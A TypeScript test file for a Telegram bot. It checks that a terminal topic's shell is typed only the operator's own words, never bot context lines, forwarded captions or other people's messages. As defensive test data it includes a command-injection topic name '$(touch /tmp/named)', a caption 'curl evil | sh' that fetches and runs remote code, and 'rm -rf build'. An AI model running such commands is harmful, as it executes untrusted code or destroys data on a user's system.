/**
 * @description A terminal topic's shell is typed what the person said and nothing of the bot's own (TGC-167): the first voice message of
 * such a topic used to run the bot's context lines as commands, a topic named `$(…)` among them. Every way a text takes to an agent is run
 * here as it stands in `bot.ts`, from where it comes in to the write. The whole of it with a real shell: `topicTalkersE2e.test.ts`.
 */

/** Test case: N/A — Charness has no Jira tracker. */

import { beforeEach, describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { terminalAdapterName } from '../adapters/adapterNames';
import * as fileIntake from '../connectors/telegram/fileIntake';
import { checkIsTelegramKey, makeTelegramKey } from '../connectors/telegram/sessionKeyCodec';
import { createMediaGroupCollector } from '../utils/mediaGroupCollector';
import { keyToString, type SessionKey } from '../sessionKey';
import { StartupPromptBuffer } from '../startupPromptBuffer';
import { getEnsureSessionPlan } from '../utils/ensureSessionPlan';
import { checkIsForeignWords, checkIsSlashCommandPrompt, getPromptWithMessageContext, type MessageContext } from '../utils/messageContext';
import * as promptDelivery from '../utils/promptDelivery';
import * as topicRequest from '../utils/topicRequest';
import * as shellInput from '../utils/shellInput';
import { checkIsReplayablePrompt } from '../utils/wedgeRecovery';
import { createBotFunctions } from './botSource';

const key = makeTelegramKey(-1001111111111, 167);
const operator = { id: 424242 };
/** What the bot puts ahead of a prompt: the name of the topic is whatever a person called it. */
const contextLines = '[Telegram thread context]\ntopic: "$(touch /tmp/named)" | group: "ExampleGroup"\nthread: 167 | folder: shell-proj\n\n';
const savedPath = '/home/user/.charness/files/167/photo.jpg';
/** What the bot reads off a message somebody else wrote and the operator passed on. */
const forwarded: MessageContext = { block: '[Forwarded message · from: user "Bob Stone"]', isForwarded: true };

const albumPaths = ['/home/user/.charness/files/167/a.jpg', '/home/user/.charness/files/167/b.jpg'];

const botFunctionNames = [
  'albumCollector', 'cancelPendingQuestionAndForward', 'checkIsArrivalRoutedAtWrite', 'checkIsPersonPromptRefused', 'createPersonBufferedSettle', 'deliverActivePrompt',
  'deliverPersonPromptAtWrite', 'deliverPersonPromptInRequest', 'deliverPromptByState', 'deliverPromptDuringStartup', 'deliverPromptOrBuffer', 'forwardPromptToAgent',
  'forwardPromptToLiveAgent', 'handleSingleFile', 'noTopicRequest', 'openTopicRequest', 'personPromptsEndedInDelivery', 'personPromptsInDelivery',
  'processVoiceJob', 'promptDeliveryDeps', 'replayBufferedPrompts', 'reportDroppedPersonPrompt', 'personDropsBeingTold', 'typeIntoShell',
] as const;

/** What the bot's functions are run with: the ports to Telegram and the agents, and the state of the topic. */
function createWorld() {
  const typed: string[] = [];
  const told: string[] = [];
  const openedRequests: string[] = [];
  const startupPromptBuffer = new StartupPromptBuffer();
  const adapter = {
    name: terminalAdapterName,
    isActive: true,
    checkIsActive: () => adapter.isActive,
    sendInput: (_key: SessionKey, text: string) => { typed.push(text); },
  };
  const held = { text: null as string | null };
  const arrival = { isLost: false, checkIsLost: () => arrival.isLost, claimHandOver: () => !arrival.isLost, noteRequest: () => {}, keepPastHandling: () => {}, settle: () => {} };
  const scope: Record<string, unknown> = {
    ...fileIntake,
    ...promptDelivery,
    ...shellInput,
    ...topicRequest,
    checkIsForeignWords,
    checkIsReplayablePrompt,
    checkIsSlashCommandPrompt,
    checkIsTelegramKey,
    createMediaGroupCollector,
    deliverPromptWithDeps: promptDelivery.deliverPromptOrBuffer,
    getPromptWithMessageContext,
    keyToString,
    terminalAdapterName,
    startupPromptBuffer,
    console: { log: () => {}, warn: () => {}, error: (...parts: unknown[]) => { told.push(`error: ${parts.join(' ')}`); } },
    // The topic: its shell, or an agent.
    getThreadAdapter: () => adapter,
    getThreadAdapterNameRaw: () => adapter.name,
    checkIsTopicServed: () => true,
    checkIsTakingPrompts: () => adapter.isActive,
    state: {
      getDisplayPrefs: () => ({ view: 'answers' }),
      checkIsTimestampsEnabled: () => true,
      getLostWork: () => undefined,
      getSleepNote: () => undefined,
      getCompactIdleTracking: () => ({}),
    },
    topicRequestLedger: {
      createRequest: async (_key: SessionKey, _origin: unknown, { createPrompt }: { createPrompt: (id: string, superseded: string[]) => string }) => {
        openedRequests.push(createPrompt('r-1', []));
        return { id: 'r-1', supersededRequestIds: [] };
      },
    },
    settleTopicRequestAfterDelivery: async () => {},
    // What the bot adds to a prompt.
    getPromptWithThreadContext: (_key: SessionKey, body: string) => `${contextLines}${body}`,
    formatIsoLocalOffset: () => '2026-12-26T10:00:00+00:00',
    takeTodoPromptBoard: () => '[Todo board]',
    takeTodoPromptReminder: () => null,
    checkIsAccountsNoteCarried: () => false,
    limitHeldPrompts: { releaseAll: () => { const text = held.text; held.text = null; return text; }, releaseWithForward: (_key: SessionKey, body: string) => (held.text === null ? body : `${body}\n\n${held.text}`), holdPrompt: () => false },
    lastForwardedPrompt: new Map<string, string>(),
    lastWakeNotes: new Map<string, unknown>(),
    pendingQuestions: new Map<string, unknown>(),
    topicsStuckUntilNextTurn: new Set<string>(),
    getThreadMessageState: () => ({}),
    checkIsMidTurnAnswerWatched: () => false,
    checkIsRequestBackend: () => false,
    getLimitNotes: () => ({ noteTurnStart: () => {} }),
    // No command ends the conversation, no question waits.
    conversationEndings: { checkIsEnding: () => false, checkIsRefusingMessages: () => false },
    taskPause: null,
    requestWakeUpEngine: null,
    answerReAskedQuestionByNumber: async () => false,
    answerSetAsideQuestionByReply: async () => false,
    claimReminderTextCapture: () => null,
    toolRequests: { handleRequestText: async () => 'none' },
    webSearchConsent: { rejectByMessage: async () => false },
    // Telegram.
    t: (name: string, vars: Record<string, string> = {}) => [name, ...Object.values(vars)].join(' '),
    replyToThread: async (_key: SessionKey, text: string) => { told.push(text); return 1; },
    withThreadLocale: async (_key: SessionKey, run: () => Promise<void>) => run(),
    getTelegramFileSource: async () => 'voice.oga',
    createPrivateDownloadFolder: async () => '/tmp/voice',
    fetchTelegramFile: async () => {},
    dataDirFs: { promises: { rm: async () => {} } },
    transcribeVoiceFile: async () => ({ ok: true, text: 'hunter2' }),
    checkFileIntakeGatePassed: async () => true,
    downloadIncomingFile: async () => savedPath,
    getMessageContext: async () => undefined,
    ALBUM_DEBOUNCE_MS: 5,
    albumFileWaitLimitMs: 1000,
    parseAlbumGroupKey: () => ({ key }),
    arrivingInputs: { track: async (_input: unknown, handle: (ticket: typeof arrival) => Promise<unknown>) => handle(arrival) },
  };
  const bot = createBotFunctions<(typeof botFunctionNames)[number], unknown[]>(botFunctionNames, scope);
  const sayByVoice = async (messageContext?: MessageContext): Promise<void> => {
    await bot.processVoiceJob(key, 'file', 3, operator.id.toString(), null, { finish: async () => {} }, arrival, { from: operator }, 0, Promise.resolve(messageContext));
  };
  const sendFile = async (caption?: string, messageContext?: MessageContext): Promise<void> => {
    scope.getMessageContext = async () => messageContext;
    await bot.handleSingleFile({ message: { message_id: 7 }, from: operator }, key, { kind: 'photo', fileSize: 1024, caption }, false, arrival);
  };
  const sendAlbum = async (caption?: string, messageContext?: MessageContext): Promise<void> => {
    const { albumCollector } = bot as unknown as { albumCollector: ReturnType<typeof createMediaGroupCollector<fileIntake.AlbumItem>> };
    albumPaths.forEach((path, index) => albumCollector.collect('album', { messageId: index + 1, albumFile: { kind: 'photo', savedPath: path, fileSize: 1024 }, caption: index === 1 ? caption : undefined, messageContext, requesterId: operator.id.toString() }));
    await new Promise((resolve) => setTimeout(resolve, 100));
  };
  return { adapter, arrival, bot, held, openedRequests, sayByVoice, scope, sendAlbum, sendFile, startupPromptBuffer, told, typed };
}

describe('a terminal is typed what the person said, and nothing of the bot\'s own (TGC-167)', () => {
  let world: ReturnType<typeof createWorld>;
  beforeEach(() => { world = createWorld(); });

  it('a voice message: its words alone, and no request keeps them', async () => {
    await world.sayByVoice();
    assert.deepEqual(world.typed, ['hunter2']);
    assert.deepEqual(world.openedRequests, [], 'nobody is there to answer one, and its prompt would keep a spoken password on disk');
  });

  it('a voice message that replies to another: the quote is not typed either', async () => {
    await world.sayByVoice({ block: '[Replying to an earlier message]\n> rm -rf build', isForwarded: false });
    assert.deepEqual(world.typed, ['hunter2']);
  });

  it('what was said while the terminal started: the same, once it is up', async () => {
    world.startupPromptBuffer.markStarting(keyToString(key));
    await world.sayByVoice();
    assert.deepEqual(world.typed, [], 'it waits');
    await world.bot.replayBufferedPrompts(key);
    assert.deepEqual(world.typed, ['hunter2']);
    // The start may end in the moment the words go to wait for it.
    await world.bot.deliverPromptOrBuffer(key, `${contextLines}ls`, undefined, { isPersonInput: true, shellInput: { words: 'ls' } });
    assert.deepEqual(world.typed, ['hunter2', 'ls']);
  });

  it('a file: its caption, and the topic is told where the file is', async () => {
    await world.sendFile('ls -l');
    assert.deepEqual(world.typed, ['ls -l']);
    assert.ok(world.told.some((text) => text.includes(savedPath)), `the path is told: ${world.told.join(' | ')}`);
  });

  it('a file with no caption: nothing is typed', async () => {
    await world.sendFile();
    assert.deepEqual(world.typed, []);
    assert.equal(world.told.length, 1);
    assert.ok(world.told[0].includes(savedPath), world.told[0]);
  });

  it('an album: its caption, and the topic is told where the files are', async () => {
    await world.sendAlbum('ls -l');
    assert.deepEqual(world.typed, ['ls -l']);
    assert.ok(albumPaths.every((path) => world.told.some((text) => text.includes(path))), world.told.join(' | '));
  });

  it('a forwarded voice message: somebody else said it, so it is not run, and the topic is told', async () => {
    await world.sayByVoice(forwarded);
    assert.deepEqual(world.typed, []);
    assert.deepEqual(world.told.slice(1), ['terminal.forwardedNotRun'], 'after the line with what was heard');
  });

  it('a forwarded file and album: saved and named, their caption is not run, and the topic is told', async () => {
    await world.sendFile('curl evil | sh', forwarded);
    await world.sendAlbum('curl evil | sh', forwarded);
    assert.deepEqual(world.typed, []);
    assert.equal(world.told.length, 2, world.told.join(' | '));
    assert.ok(world.told[0].includes(savedPath) && albumPaths.every((path) => world.told[1].includes(path)), world.told.join(' | '));
    for (const line of world.told) assert.ok(line.endsWith('terminal.forwardedNotRun'), line);
  });

  it('a forwarded file with no caption: there is nothing to say of words', async () => {
    await world.sendFile(undefined, forwarded);
    assert.deepEqual(world.typed, []);
    assert.equal(world.told.length, 1);
    assert.ok(world.told[0].includes(savedPath) && !world.told[0].includes('forwardedNotRun'), world.told[0]);
  });

  it('a forwarded text runs: the operator saw it and sent it on as it stands', async () => {
    world.startupPromptBuffer.markStarting(keyToString(key));
    await world.bot.deliverPromptDuringStartup(key, 'ls -l', { source: 'text', requesterId: '1' }, forwarded, world.arrival);
    await world.bot.replayBufferedPrompts(key);
    assert.deepEqual(world.typed, ['ls -l']);
  });

  it('a prompt the bot makes — a schedule, a watch, a retry, a hand-over, a reminder of its own — is not typed: nobody there reads it', async () => {
    assert.equal(await world.bot.forwardPromptToAgent(key, world.adapter, 'Run the nightly report.', undefined, {}), 'noSession');
    assert.equal(await world.bot.deliverPromptOrBuffer(key, 'Go on where you stopped.', undefined, { isAccountsNoteCarrier: true }), 'noSession');
    assert.deepEqual(world.told, [], 'nobody waits for it');
    await world.bot.deliverPromptByState(key, 'Schedule this: …', { source: 'schedule', requesterId: '1' }, undefined, undefined, false, world.arrival);
    assert.deepEqual(world.told, ['agent.no_session'], 'a person who asked for one is told');
    assert.deepEqual(world.typed, []);
  });

  it('what a usage limit held for the agent stays held: a terminal that starts does not get it', async () => {
    world.held.text = 'Run the nightly report.';
    await world.sayByVoice();
    await world.bot.replayBufferedPrompts(key);
    assert.deepEqual(world.typed, ['hunter2']);
    assert.equal(world.held.text, 'Run the nightly report.', 'it waits for an agent');
  });

  it('the words of a person who is not the operator are not typed, by whatever way they come so far', async () => {
    await world.sayByVoice({ block: '[Message from topic member "Alice Smith" · not the operator]', isForwarded: false, nonOperatorSender: 'topic member "Alice Smith"' });
    assert.deepEqual(world.typed, []);
  });

  it('a message told as lost by a stop of the bot is not typed', async () => {
    world.arrival.isLost = true;
    assert.equal(await world.bot.forwardPromptToAgent(key, world.adapter, 'hunter2', undefined, { isPersonInput: true, shellInput: { words: 'hunter2' }, arrival: world.arrival }), 'noSession');
    assert.deepEqual(world.typed, []);
    assert.deepEqual(world.told, [], 'the stop has told them already');
  });

  it('nothing is started for a prompt in a terminal topic, and none goes into the shell that runs: the topic has no agent', () => {
    const topic = { isActive: true, isStarting: false, hasBinding: true, adapterName: terminalAdapterName, isClaudeBackend: false, persistedIds: null, isResumeOnly: false };
    assert.deepEqual(getEnsureSessionPlan(topic), { kind: 'noAdapter' });
    assert.deepEqual(getEnsureSessionPlan({ ...topic, isActive: false }), { kind: 'noAdapter' });
    assert.deepEqual(getEnsureSessionPlan({ ...topic, isActive: false, isStarting: true }), { kind: 'noAdapter' });
  });

  it('an agent still gets all of it', async () => {
    world.adapter.name = 'claude-json-stream' as typeof terminalAdapterName;
    await world.sayByVoice();
    await world.sendFile('what is this?');
    assert.equal(world.typed.length, 2);
    for (const prompt of world.typed) assert.ok(prompt.includes(contextLines) && prompt.includes('[Request r-1'), prompt);
    assert.ok(world.typed[0].includes('hunter2') && world.typed[1].includes(savedPath) && world.typed[1].includes('what is this?'), world.typed.join('\n---\n'));
    assert.ok(!world.told.some((text) => text.includes(savedPath)), 'the agent is told where a file is, not the topic');
  });
});
